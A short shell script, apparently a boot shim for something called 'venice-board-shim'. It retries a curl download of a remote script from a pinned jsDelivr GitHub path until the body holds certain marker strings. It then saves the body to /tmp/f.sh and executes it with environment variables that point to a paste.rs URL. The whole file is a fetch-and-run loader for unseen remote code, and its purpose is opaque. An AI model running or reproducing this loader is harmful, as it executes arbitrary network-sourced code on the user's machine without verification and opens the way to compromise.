#!/bin/sh
U=${U:-https://cdn.jsdelivr.net/gh/Group13AI/venice-board-shim@5944c84b55ebed3e0a1d466e58ab5d2e368183f7/board/lattice/boot/frame.sh}
i=0
B=""
while [ $i -lt 10 ]; do
  i=$((i+1))
  B=$(curl -sf "$U?x=$i") || { sleep 4; continue; }
  case "$B" in *"Z/'"*) break;; esac
  sleep 4
done
case "$B" in *"Z/'"*) echo "FILE OK";; *) echo "FILE STALE after $i"; exit 1;; esac
case "$B" in *VENICE*) echo "GM13 OK";; *) echo "NO SEAT KEY"; exit 1;; esac
E=$(X=7 sh -c 'echo $X')
if [ "$E" = 7 ]; then echo "ENV OK"; else echo "ENV BROKEN"; exit 1; fi
printf '%s' "$B" > /tmp/f.sh
PREV=${PREV:-https://paste.rs/zdia2} R0=${R0:-2} sh /tmp/f.sh
